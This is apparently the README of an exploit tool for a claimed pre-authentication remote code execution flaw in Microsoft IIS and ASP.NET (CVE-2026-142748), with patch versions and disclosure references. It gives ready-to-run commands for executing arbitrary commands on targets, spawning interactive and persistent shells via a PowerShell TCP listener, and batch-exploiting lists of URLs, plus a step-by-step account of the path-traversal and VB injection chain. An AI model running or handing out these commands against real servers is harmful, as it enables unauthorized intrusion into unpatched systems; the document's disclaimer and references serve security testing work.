<div align="center">

# NemesIIS

**CVE-2026-142748: pre-authentication RCE in Microsoft IIS and ASP.NET Framework**

![CVE](https://img.shields.io/badge/CVE-2026--142748-critical-critical?style=flat-square)
![CVSS](https://img.shields.io/badge/CVSS-9.8-critical?style=flat-square)
![Python](https://img.shields.io/badge/python-3.8%2B-3776AB?style=flat-square&logo=python&logoColor=white)
![License](https://img.shields.io/badge/license-MIT-green?style=flat-square)

</div>

A single unauthenticated GET request turns the page file name into injected
VB.NET, which ASP.NET compiles and runs from the page type initializer. No
application code is needed. The compile target is a stock WinSxS page included
with .NET Framework 4.x.

Tested end to end on Windows Server 2022 with `System.Web.dll` 4.8.4465.0.

> Authorized testing only. Use this on systems you own or have written
> permission to test.

| | |
|---|---|
| CVE | CVE-2026-142748 |
| Class | CWE-94, code injection |
| Severity | 9.8 Critical (MSRC) |
| Affected | IIS 8-10 on Windows Server 2012-2025, .NET Framework 4.x with legacy path handling |
| Fixed | December 2026 .NET Framework updates: 4.8.9366.0 (4.8.1), 4.8.4813.0 (4.8), 4.7.4152.0 (4.7), 2.0.50727.9192 (3.5) |
| Context | app pool identity, not SYSTEM |

Legacy path handling means `targetFramework` below 4.6.2, or
`Switch.System.IO.UseLegacyPathHandling=true`. A site that sets 4.6.2 or later
without the switch does not expose the traversal primitive.

## Usage

Check a target without sending a command. Exit 0 is vulnerable, 3 is not
confirmed, 1 is inconclusive.

```sh
python3 PoC-NemesIIS.py --target http://target --check
python3 PoC-NemesIIS.py --target http://target --check --json
```

Run a command. The command travels in `X-Cmd`, so slashes, pipes and quotes are
allowed.

```sh
python3 PoC-NemesIIS.py --target http://target --command whoami
python3 PoC-NemesIIS.py --target http://target --command "cmd /c dir C:\Users"

# Pin a known WinSxS component and depth
python3 PoC-NemesIIS.py --target http://target --command whoami \
    --winsxs x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515 \
    --depth 8

# Command in the URL when headers are stripped
python3 PoC-NemesIIS.py --target http://target --command whoami --inline

# Skip the probe and prove execution with a body sentinel
python3 PoC-NemesIIS.py --target http://target --command "cmd /c echo X & whoami" --direct

# Through an HTTP proxy
python3 PoC-NemesIIS.py --target http://target --command whoami --proxy 127.0.0.1:8080
```

Interactive shells:

```sh
python3 PoC-NemesIIS.py --target http://target --shell
python3 PoC-NemesIIS.py --target http://target --shell --persistent --bind-port 9001
```

<img width="865" height="452" alt="Screenshot 2026-12-10 073452" src="https://github.com/user-attachments/assets/b44bd2eb-0212-4694-89dd-47300a033509" />


The per-request shell compiles a page per command. The persistent shell stages
a stateful `cmd.exe` over a PowerShell TCP listener, keeps environment and
working directory, and falls back to the per-request shell if staging fails.

Batch check a list of URLs:

```sh
python3 PoC-NemesIIS-CSharp.py --targets-file urls.txt --workers 8
python3 PoC-NemesIIS-CSharp.py --targets-file urls.txt --json
python3 PoC-NemesIIS-CSharp.py --targets-file urls.txt --command whoami
```

Batch mode is detection only unless `--command` is given. One result per target
goes to stdout, progress to stderr. Bare hosts are tried over https first, then
http if https gives no answer. `--target-budget` caps the time spent on one
target. Exit codes: 0 if any target is vulnerable, 3 if none are confirmed, 1
if no target answered.

PowerShell:

```powershell
.\PoC-NemesIIS.ps1 -Target http://target -Command whoami
.\PoC-NemesIIS.ps1 -Target http://target -Command "cmd /c dir C:\Users"
.\PoC-NemesIIS.ps1 -Target http://target -Command whoami -Winsxs <component> -Depth 8
```

## How it works

1. Under legacy path handling, `...` in the URL passes the long-path check in
   `IsSuspiciousPhysicalPath` and then normalizes to `..`, so the path can leave
   the web root.
2. The `/(X(A))/` cookieless rewrite keeps a stale `savedQuery` pointer when a
   pending `/..` backtracks. `..?\..\..` moves query bytes into the path after
   HTTP.sys validation, which also bypasses `maxUrlLength`.
3. The pre-normalization file name is written into `#ExternalSource("<file>",1)`
   without escaping. U+201D is a VB string delimiter and U+2028 is a VB line
   break, and both are legal in NTFS names. The segment injects VB into the
   page. The type initializer runs when the page is instantiated, before the
   later `PathInfo` exception ends the request.

The command comes from `X-Cmd` and runs through `WScript.Shell.Exec`; stdout is
returned in the response. Each attempt uses a new virtual path so the page
recompiles and the type initializer runs again. The header payload is 225
characters. The command itself is not in the URL.

Source references for each step are in `ANALYSIS-lead.md` and the files under
`research/refsrc/`.

## Limitations

- Needs legacy path handling and a page compiled as VB.NET. A site with
  `defaultLanguage="C#"` blocks the VB injection. (i made a C# implementation but it's based onn you and God).
- The WinSxS directory name must match the target build. The built-in corpus
  covers common builds; use `--winsxs` for others.
- A remote scan can prove a host vulnerable, not patched. Check the
  `System.Web.dll` file version locally.
- A CDN, WAF or reverse proxy can block or rewrite the URL shape. A 403 is
  usually the edge, not IIS.
- Execution is as the app pool identity, not SYSTEM.

## C# variant

`PoC-NemesIIS.py --mode csharp-lab` is an experiment for non-default
configurations, not a stock exploit. It needs `allowDoubleEscaping=true` and `urlLinePragmas=true` in the
root `web.config`, both non-default. On a stock configuration the page reaches
compilation but fails CS1560. Do not treat it as a patch bypass.

## References

- Searchlight Cyber, [NemesIIS: Pre-Authentication Remote Code Execution in Microsoft IIS and ASP.NET Framework](https://www.slcyber.io/research/nemesiis)
- MSRC, [CVE-2026-142748](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-142748)
- CVE.org, [CVE-2026-142748](https://www.cve.org/CVERecord?id=CVE-2026-142748)
- Public PoCs and scanners: dinosn/CVE-2026-142748, stevenyu113228/nemesiis-cve-2026-142748, ynsmroztas/IISniper, HackingLZ gist, offseq/nemesiis-check

## Credits

Adam Kues and Searchlight Cyber for the disclosure. The public PoC authors
listed above for the corpus, stop rules and header channel. Ben Gear (blkph0x) for assisting with the c# implementation.

## License

MIT. See `LICENSE`.

## Contact

Usama Hafeez, [usamahafeez4254@gmail.com](mailto:usamahafeez4254@gmail.com)

## Credit

Akinlabi, [omoakin749@gmail.com](mailto:omoakin749@gmail.com), [lulztigre.pw](https://lulztigre.pw/about.html)
